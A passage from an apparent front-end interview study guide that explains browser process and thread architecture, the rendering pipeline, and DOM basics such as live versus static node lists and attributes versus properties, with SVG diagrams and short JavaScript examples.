  <text x="200" y="218" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Worth it for pure computation longer than a frame.</text>
</svg>
```

Earn-its-keep cases: **CPU-bound work** that would otherwise block the main thread — parsing large JSON/CSV, image processing, cryptography, running a diffing/search algorithm, syntax highlighting. It's *not* for I/O (fetch is already async and off-thread) and not for DOM work (workers can't touch the DOM). The rule of thumb: if a task is pure computation over data and takes more than a frame, a worker keeps the UI responsive. Related: **Service Workers** are a different thing (a network proxy), covered under caching.

### Q12. Node.js runs JavaScript but has no `document`. Why? What does this tell you about the browser?

Node.js embeds **V8 — the JS engine — without Blink, the rendering engine.** `document`, `window`, the DOM API, `fetch`'s original form, and CSSOM all live in the *rendering engine*, not the language or the JS engine. So Node has the language (closures, promises, the event loop concept) but none of the browser's document object model.

This is a clean demonstration of the earlier point: **the JS engine and the rendering engine are separable.** The DOM is not part of JavaScript; it's a set of host objects the browser injects into the global scope. It also explains why server-side rendering libraries need `jsdom` (a JS reimplementation of the DOM) to run component code outside a browser, and why "isomorphic" code must guard `typeof window !== 'undefined'`. Cross-reference the Testing primer's note on `jsdom` limits.

### Q13. What is IPC in the browser and why should a front-end engineer care?

**IPC (inter-process communication)** is how the sandboxed renderer talks to the privileged browser process and the GPU process — since the renderer can't touch disk, network, or the screen directly, it *messages* another process to do it. Every navigation, network request, cookie read, and final composite crosses an IPC boundary.

Why care: it's a real, if usually small, cost, and it explains architecture. A renderer asking the browser process for a cookie or a file is not free. More importantly, IPC is *why* the security model works — the boundary is enforceable because it's a process boundary with message passing, not a function call. For day-to-day work you rarely optimize IPC directly, but knowing it exists explains why some operations that "feel local" (storage, some device APIs) are actually asynchronous round-trips.

### Q14. How is the browser both an application *and* a platform? What implications does that have?

A browser is a shipped application (chrome, tabs, settings) *and* a runtime platform that executes untrusted third-party programs (every website). That dual nature drives its defining constraints:

- **Untrusted code by default** — every page is potentially hostile, so renderers are sandboxed and the **same-origin policy** isolates sites. You never get to assume the code is friendly.
- **Backwards compatibility forever** — the web can't break old sites, so the platform accretes APIs and rarely removes them. This is why there's `var` *and* `let`, `XMLHttpRequest` *and* `fetch`.
- **Capability negotiation** — new powers (camera, notifications, clipboard) are permission-gated and feature-detected, because you're running on an unknown version of an unknown engine.

Implication for engineers: you code defensively against an environment you don't control — feature-detect, degrade gracefully, and never trust the client. This mindset underpins the Security and Web Performance topics.

### Q15. What's the difference between the compositor thread and the main thread, and why does it decide whether scrolling is smooth?

The **main thread** runs JS, style, layout, and paint. The **compositor thread** takes the already-painted layers and moves/combines them (scrolling the page, applying `transform`/`opacity`) — independently of the main thread.

This split is why scrolling *can* stay at 60fps even while the main thread is busy: the compositor just shifts existing layers. But you can break it. A **non-passive** `wheel`/`touchstart` listener forces the browser to wait for the main thread (in case you call `preventDefault`), coupling scroll to the busy thread and causing jank. Declaring `{ passive: true }` promises you won't prevent default, letting the compositor scroll freely:

```javascript
el.addEventListener('touchstart', onTouch, { passive: true }); // compositor can scroll now
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 294" role="img" aria-label="With a passive listener the compositor scrolls at once, without it the scroll waits for the busy main thread" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Why a passive listener scrolls smoothly</text>
  <text x="10" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">{ passive: true }</text>
  <text x="10" y="71.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Main</text>
  <text x="10" y="109.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Compositor</text>
  <rect x="92" y="54" width="168" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="176.0" y="71.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">busy with JS</text>
  <rect x="264" y="54" width="66" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="297.0" y="71.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">handler</text>
  <rect x="122" y="92" width="266" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="255.0" y="109.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">scrolls at once</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="118.0,84.0 118.0,122.0"/>
  <text x="118" y="134" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">touch</text>
  <text x="10" y="154" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Not passive</text>
  <text x="10" y="183.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Main</text>
  <text x="10" y="221.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Compositor</text>
  <rect x="92" y="166" width="168" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="176.0" y="183.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">busy with JS</text>
  <rect x="264" y="166" width="66" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="297.0" y="183.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">handler</text>
  <rect x="122" y="204" width="208" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="226.0" y="221.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">waits: it might preventDefault</text>
  <rect x="334" y="204" width="54" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="361.0" y="221.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">scroll</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="118.0,196.0 118.0,234.0"/>
  <text x="118" y="246" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">touch</text>
  <text x="200" y="269" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Passive promises that you will not cancel the scroll.</text>
  <text x="200" y="286" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">So the compositor need not ask the main thread.</text>
</svg>
```

Same story for animations: transform/opacity = compositor-only = smooth; width/top/left = main-thread layout = janky. This is the runtime-performance payoff of the multi-thread model.

### Q16. Give the one-paragraph "how a page becomes pixels" answer you'd give a senior interviewer.

"The browser process fetches the HTML over DNS→TCP→TLS→HTTP and streams it into a sandboxed renderer. The rendering engine parses HTML into the **DOM** incrementally, and CSS into the **CSSOM** — CSS is render-blocking, and any synchronous script pauses parsing while V8 executes it. DOM and CSSOM combine into the **render tree**, which drives **layout** (computing geometry) and **paint** (recording draw commands into layers) on the main thread. Those layers go to the **GPU process**, which rasterizes and **composites** them into the frame on screen. From then on the **event loop** on the main thread drives everything — running tasks and microtasks, handling events, and re-running the pipeline as needed, ideally within a 16.6ms frame budget. The whole job of front-end performance is keeping that main thread free so the pipeline can hit every frame."

That answer hits every anchor: multi-process, incremental parse, render-blocking CSS, parser-blocking JS, layout/paint/composite, GPU, event loop, frame budget. Each clause is a topic in this primer.

## HTML & the DOM

### Summary

**What this topic covers**

The bridge between the HTML you write and the tree your JavaScript manipulates. The central, interview-critical idea: **the DOM is not your HTML.** HTML is a *string of bytes* — a serialization format. The **DOM (Document Object Model)** is a live, in-memory *tree of objects* that the browser's parser builds from that string, that CSS and JS then modify, and that the browser renders. `document.body.innerHTML` and "View Source" can disagree because one is the current tree and the other is the original text. This topic covers how the parser builds the tree, the anatomy of the tree (nodes, elements, attributes, text nodes), the **DOM API** you use to read and mutate it, **semantic HTML** and why it matters for accessibility and structure, batching tools like **`DocumentFragment`**, the trap of **live vs static** node lists, and how synchronous scripts pause parsing (a preview of `defer`/`async`). The 16 questions treat the DOM as what it really is to an engineer: a data structure you traverse and mutate, with a real performance cost when you do.

**Mental model**

Think: **HTML is source code; the DOM is the running data structure; the rendered page is the output.** The parser is a compiler front-end — it tokenizes the HTML byte stream and constructs a tree of node objects, fixing up malformed markup along the way (HTML is famously forgiving; the parser inserts missing `<tbody>`, closes unclosed tags, etc.). Once built, the tree is *live*: JS can create, move, and delete nodes, and the browser keeps the rendered output in sync. Every node is an object with properties (`textContent`, `children`, `parentNode`) and every element exposes methods (`querySelector`, `setAttribute`, `append`). The performance mental model layered on top: **reading layout-dependent properties or writing to the DOM can force the browser to recompute layout.** So you don't think of DOM operations as free field access — you think of them as calls into the rendering engine that may trigger reflow. Batch your reads, batch your writes, and mutate off-screen structures (`DocumentFragment`) before attaching them. The DOM is a tree you own; treating it carelessly is where jank is born.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 295" role="img" aria-label="The HTML source text stays the same while JavaScript appends a node to the live DOM tree built from it" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">Same page, two different things</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="80" y="48" text-anchor="middle">HTML: a string</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="300" y="48" text-anchor="middle">DOM: a live tree</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="58" width="140" height="92" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="22" y="78" text-anchor="start">&lt;body&gt;</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="34" y="93" text-anchor="start">&lt;ul&gt;</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="46" y="108" text-anchor="start">&lt;li&gt;One&lt;/li&gt;</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="34" y="123" text-anchor="start">&lt;/ul&gt;</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="22" y="138" text-anchor="start">&lt;/body&gt;</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="252" y="58" width="96" height="28" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="300" y="76.1" text-anchor="middle">body</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="252" y="106" width="96" height="28" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="300" y="124.1" text-anchor="middle">ul</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="206" y="158" width="84" height="28" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="248" y="176.1" text-anchor="middle">li</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="310" y="158" width="80" height="28" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="350" y="176.1" text-anchor="middle">li</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="206" y="206" width="84" height="28" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="248" y="224.1" text-anchor="middle">"One"</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="310" y="206" width="80" height="28" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="350" y="224.1" text-anchor="middle">"Two"</text>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="300,86 300,106"/>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="300,134 248,158"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="300,134 350,158"/>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="248,186 248,206"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="350,186 350,206"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="150,72 242,72"/>
  <path fill="currentColor" fill-opacity=".8" d="M250,72L242,76.5L242,67.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="65" text-anchor="middle">parse</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="80" y="172" text-anchor="middle">View Source keeps</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="80" y="187" text-anchor="middle">showing one item.</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="10" y="244" width="140" height="42" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="80" y="261.6" text-anchor="middle">ul.append(li)</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="80" y="276.6" text-anchor="middle">runs later</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="150,265 350,265 350,246"/>
  <path fill="var(--accent)" d="M350,238L354.5,246L345.5,246Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="245" y="284" text-anchor="middle">Elements panel shows two.</text>
</svg>
```

**Key terms**

- **HTML** — the serialized markup text; a *format*, not the tree. What the server sends and "View Source" shows.
- **DOM** — the live in-memory object tree the parser builds from HTML; what `document` gives you.
- **Node** — the base type of everything in the tree (elements, text, comments, the document itself).
- **Element** — a node corresponding to a tag (`<div>`); a subtype of Node with attributes and children.
- **Text node** — a node holding character data; the whitespace between tags becomes text nodes too.
- **Attribute vs property** — HTML attribute (`setAttribute`, the initial serialized value) vs the DOM object's live JS property (`el.value`); they can diverge.
- **Semantic HTML** — using elements for their meaning (`<nav>`, `<button>`, `<main>`) so the structure is machine-readable for a11y and SEO.
- **DocumentFragment** — a lightweight, off-document container node; append to it, then insert once, to avoid repeated reflow.
- **Live NodeList / HTMLCollection** — a collection that auto-updates as the DOM changes (`getElementsByTagName`, `.children`).
- **Static NodeList** — a snapshot that does *not* update (`querySelectorAll`).
- **CSSOM** — the parallel tree the browser builds from CSS; combines with the DOM to render (next topic).
- **Parser-blocking script** — a synchronous `<script>` that pauses DOM construction while it downloads and runs.

**Why interviewers ask this**

"What is the DOM?" is the fastest way to sort candidates. A weak answer says "the DOM is the HTML." A strong answer says "the DOM is the object tree the browser builds *from* the HTML, and they can differ — the HTML is a one-time text input; the DOM is the live structure." From there, interviewers probe whether you understand the *cost* of DOM manipulation, because that's where real bugs and jank live: do you know that `querySelectorAll` returns a static list but `.children` is live? That reading `offsetHeight` in a loop after each write causes **layout thrashing**? That building a list with a `DocumentFragment` beats appending 1,000 nodes one at a time? Senior signal is treating the DOM as a performance-sensitive data structure, not a magic bag of elements. It also gates the whole rendering-path conversation — you can't discuss reflow without knowing what's reflowing.

**Common confusions**

- "The DOM is the HTML" — no. HTML is the serialized text; the DOM is the live object tree built from it and mutated afterward. `document.documentElement.outerHTML` reflects the *current* tree, not the original source.
- "innerHTML and the source are the same" — after any JS mutation (or parser fix-ups of invalid markup), they diverge. View-Source shows bytes; DevTools' Elements panel shows the live DOM.
- "querySelectorAll returns a live list" — it's **static** (a snapshot). `getElementsByClassName`/`.children` are **live**. Iterating a live list while mutating it is a classic infinite-loop/skip bug.
- "Attributes and properties are the same" — `setAttribute('value', 'x')` sets the initial attribute; the user typing changes the `.value` *property*, and the attribute won't follow. They're linked but distinct.
- "The virtual DOM is the DOM" — the virtual DOM (React) is a JS object *description* used to compute minimal real-DOM changes; it's a library optimization, not a browser concept.
- "Whitespace doesn't create nodes" — it does; text nodes for indentation are why `firstChild` is often a text node, not the first element (use `firstElementChild`).

**What follows from this topic**

The DOM is one half of what the browser renders; the other half is the **CSSOM**, and combining them is the **Critical Rendering Path** — the next topic. The cost of DOM reads/writes previews **runtime web performance** (reflow vs repaint, layout thrashing, virtualization). Semantic HTML previews the **Accessibility** topic (the accessibility tree is derived from semantic DOM). Parser-blocking scripts preview the **`defer`/`async`** discussion in the rendering path. And `addEventListener` on DOM nodes leads straight into the **DOM Events** topic (capture/bubble, delegation).

### Q1. What is the DOM, and how is it different from HTML?

**HTML** is a **serialization format** — a string of text (bytes) describing the page. **The DOM (Document Object Model)** is the **live, in-memory tree of objects** the browser's parser *builds from* that HTML, exposes to JavaScript via `document`, and keeps in sync with what's rendered.

The distinction is the whole answer:
- HTML is a one-time *input*; the DOM is a *living structure* you can read and mutate after load.
- They can **diverge**: the parser fixes invalid markup (inserts `<tbody>`, closes tags), and any JS that runs `element.append(...)` changes the DOM without changing the original HTML source.

```javascript
// The HTML said <p>Hi</p>. After this line the DOM differs from the source:
document.querySelector('p').textContent = 'Changed';
// "View Source" still shows "Hi"; the DOM (and DevTools Elements) shows "Changed".
```

Mental model: **HTML is source code, the DOM is the running data structure, the pixels are the output.** Confusing the source string with the live tree is the most common junior tell.

### Q2. How does the browser build the DOM from an HTML byte stream?

The parser runs a pipeline, **incrementally** as bytes arrive (it doesn't wait for the whole file):

```
bytes → characters (decode via charset) → tokens (<div>, "text", </div>)
      → nodes → DOM tree
```

- **Tokenizing**: the parser scans the character stream and emits tokens for start tags, end tags, and text.
- **Tree construction**: tokens become node objects linked into the tree, with parent/child/sibling relationships.
- **Error recovery**: HTML parsing is defined to be lenient — unclosed tags get closed, misnested tags get reordered, missing `<tbody>` gets inserted. That's why "invalid" HTML still renders (and why the DOM often differs from the literal source).

Because it's incremental, the browser can start rendering before the HTML finishes downloading — but a synchronous `<script>` **pauses** this construction (Q11). The parser also kicks off a **preload scanner** that looks ahead for `<img>`, `<link>`, `<script>` to start downloads early even while blocked.

### Q3. Walk the node types in the DOM tree. What's a Node vs an Element?

**Node** is the base interface; everything in the tree is a Node. **Element** is a subtype of Node (tags). The common node types:

- **Document** — the root (`document`); the entry point.
- **Element** — a tag: `<div>`, `<p>`, `<button>`. Has attributes and can have children.
- **Text** — character data between tags. Whitespace/indentation becomes Text nodes too.
- **Comment** — `<!-- ... -->`.
- **DocumentFragment** — a lightweight container not attached to the document (Q9).

The trap this creates: node-level traversal includes text nodes, element-level traversal skips them.

```javascript
el.childNodes      // NodeList — includes text nodes (whitespace!)
el.children        // HTMLCollection — elements only
el.firstChild      // often a whitespace Text node
el.firstElementChild // the first actual element — usually what you want
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 240" role="img" aria-label="The children of a list include text nodes for the whitespace between its two item elements" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Whitespace is a node too</text>
  <rect x="170" y="30" width="60" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200.0" y="47.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">&lt;ul&gt;</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="200.0,56.0 200.0,68.0 47.0,68.0 47.0,82.0"/>
  <rect x="14" y="82" width="66" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="47.0" y="100.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">space</text>
  <text x="47" y="126" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Text</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="200.0,56.0 200.0,68.0 123.0,68.0 123.0,82.0"/>
  <rect x="90" y="82" width="66" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="123.0" y="100.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">&lt;li&gt;</text>
  <text x="123" y="126" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Element</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="200.0,56.0 200.0,68.0 199.0,68.0 199.0,82.0"/>
  <rect x="166" y="82" width="66" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="199.0" y="100.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">space</text>
  <text x="199" y="126" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Text</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="200.0,56.0 200.0,68.0 275.0,68.0 275.0,82.0"/>
  <rect x="242" y="82" width="66" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="275.0" y="100.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">&lt;li&gt;</text>
  <text x="275" y="126" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Element</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="200.0,56.0 200.0,68.0 351.0,68.0 351.0,82.0"/>
  <rect x="318" y="82" width="66" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="351.0" y="100.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">space</text>
  <text x="351" y="126" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Text</text>
  <text x="14" y="156" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">childNodes: all 5</text>
  <text x="386" y="156" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">firstChild: whitespace Text</text>
  <text x="14" y="180" text-anchor="start" font-size="12.5" font-weight="600" fill="var(--accent)">children: the 2 elements</text>
  <text x="386" y="180" text-anchor="end" font-size="11.5" fill="var(--accent)">firstElementChild: &lt;li&gt;</text>
  <text x="200" y="215" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Here each tag sits on its own indented line,</text>
  <text x="200" y="232" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">so the line breaks and indents become Text nodes.</text>
</svg>
```

Interviewers use this to see if you know why `firstChild` "unexpectedly" returns whitespace: because indentation is a real Text node in the tree.

### Q4. What's the difference between an HTML attribute and a DOM property?

An **attribute** is what's written in the HTML and set via `getAttribute`/`setAttribute` — it's the *initial, serialized* value. A **property** is a field on the live DOM object. They're linked at parse time but **can diverge** afterward:

```html
<input id="name" value="alice">
```
```javascript
const el = document.getElementById('name');
el.getAttribute('value'); // "alice"  — the attribute (initial)
el.value;                 // "alice"  — the property (current)

// User types "bob" in the field:
el.value;                 // "bob"    — property tracks live state
el.getAttribute('value'); // "alice"  — attribute still the initial value!
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 230" role="img" aria-label="After the user types, the value property changes while the value attribute keeps its initial value" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Attribute and property drift apart</text>
  <text x="56" y="70" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">HTML parsed</text>
  <text x="56" y="136" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">User types</text>
  <text x="56" y="152" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">"bob"</text>
  <text x="180" y="44" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">attribute</text>
  <text x="320" y="44" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">property</text>
  <rect x="120" y="52" width="120" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="180.0" y="71.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">"alice"</text>
  <rect x="260" y="52" width="120" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="320.0" y="71.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">"alice"</text>
  <rect x="120" y="128" width="120" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="180.0" y="147.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">"alice"</text>
  <rect x="260" y="128" width="120" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="320.0" y="147.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">"bob"</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="180.0,82.0 180.0,121.0"/>
  <path d="M180.0,128.0L176.0,121.0L184.0,121.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="320.0,82.0 320.0,121.0"/>
  <path d="M320.0,128.0L316.0,121.0L324.0,121.0Z" fill="var(--accent)"/>
  <text x="188" y="109" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">unchanged</text>
  <text x="328" y="109" text-anchor="start" font-size="11.5" fill="var(--accent)">live</text>
  <text x="180" y="178" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">getAttribute('value')</text>
  <text x="320" y="178" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">el.value</text>
  <text x="200" y="205" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The attribute is the initial value in the HTML.</text>
  <text x="200" y="222" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The property is what the field holds now.</text>
</svg>
```

Rules of thumb: read/write **properties** (`.value`, `.checked`, `.className`) for live state; use **attributes** for custom `data-*` values and initial config. Some attributes reflect to properties (`id`, `href`) and some don't (`value` after user input). Getting this wrong is a classic form-bug source.

### Q5. What is semantic HTML and why does it matter to an engineer (not a designer)?

**Semantic HTML** means choosing elements for their *meaning*, not their default appearance: `<nav>`, `<header>`, `<main>`, `<article>`, `<button>`, `<label>` instead of a soup of `<div>` and `<span>`. It matters for engineering reasons, not aesthetics:

- **Accessibility** — the browser derives the **accessibility tree** from the semantic DOM. A `<button>` is focusable, keyboard-activatable, and announced as "button" for free; a `<div onclick>` is none of those unless you manually add `role`, `tabindex`, and key handlers.
- **Behavior for free** — `<button>` fires on Enter/Space and participates in forms; `<a href>` is navigable and right-click-openable. Rebuilding that on a `<div>` is bug-prone.
- **Structure/SEO** — landmarks (`<nav>`, `<main>`) let assistive tech and crawlers understand the page.

The engineer's rule: **reach for the semantic element first; add ARIA only to fill gaps** ("no ARIA is better than bad ARIA"). This threads directly into the Accessibility topic.

### Q6. Live vs static node lists — what's the difference and why is it a bug magnet?

A **live** collection auto-updates as the DOM changes; a **static** collection is a frozen snapshot.

| API | Type | Live? |
|---|---|---|
| `getElementsByTagName` / `getElementsByClassName` | HTMLCollection | **Live** |
| `element.children` | HTMLCollection | **Live** |
| `querySelectorAll` | NodeList | **Static** |
| `childNodes` | NodeList | **Live** |

The classic bug — iterating a **live** list while mutating it:

```javascript
const items = document.getElementsByClassName('item'); // LIVE
for (let i = 0; i < items.length; i++) {
  items[i].remove(); // removing shrinks the live list → indices shift → skips elements
}
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 262" role="img" aria-label="Removing items by index from a live list skips B and D because the list shifts left after each removal" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Removing from a live list skips elements</text>
  <text x="14" y="52" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">i = 0</text>
  <rect x="66" y="34" width="46" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="89.0" y="52.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A</text>
  <text x="89" y="76" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">0</text>
  <rect x="112" y="34" width="46" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="135.0" y="52.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">B</text>
  <text x="135" y="76" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">1</text>
  <rect x="158" y="34" width="46" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="181.0" y="52.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C</text>
  <text x="181" y="76" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">2</text>
  <rect x="204" y="34" width="46" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="227.0" y="52.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">D</text>
  <text x="227" y="76" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">3</text>
  <text x="264" y="52" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">removes A</text>
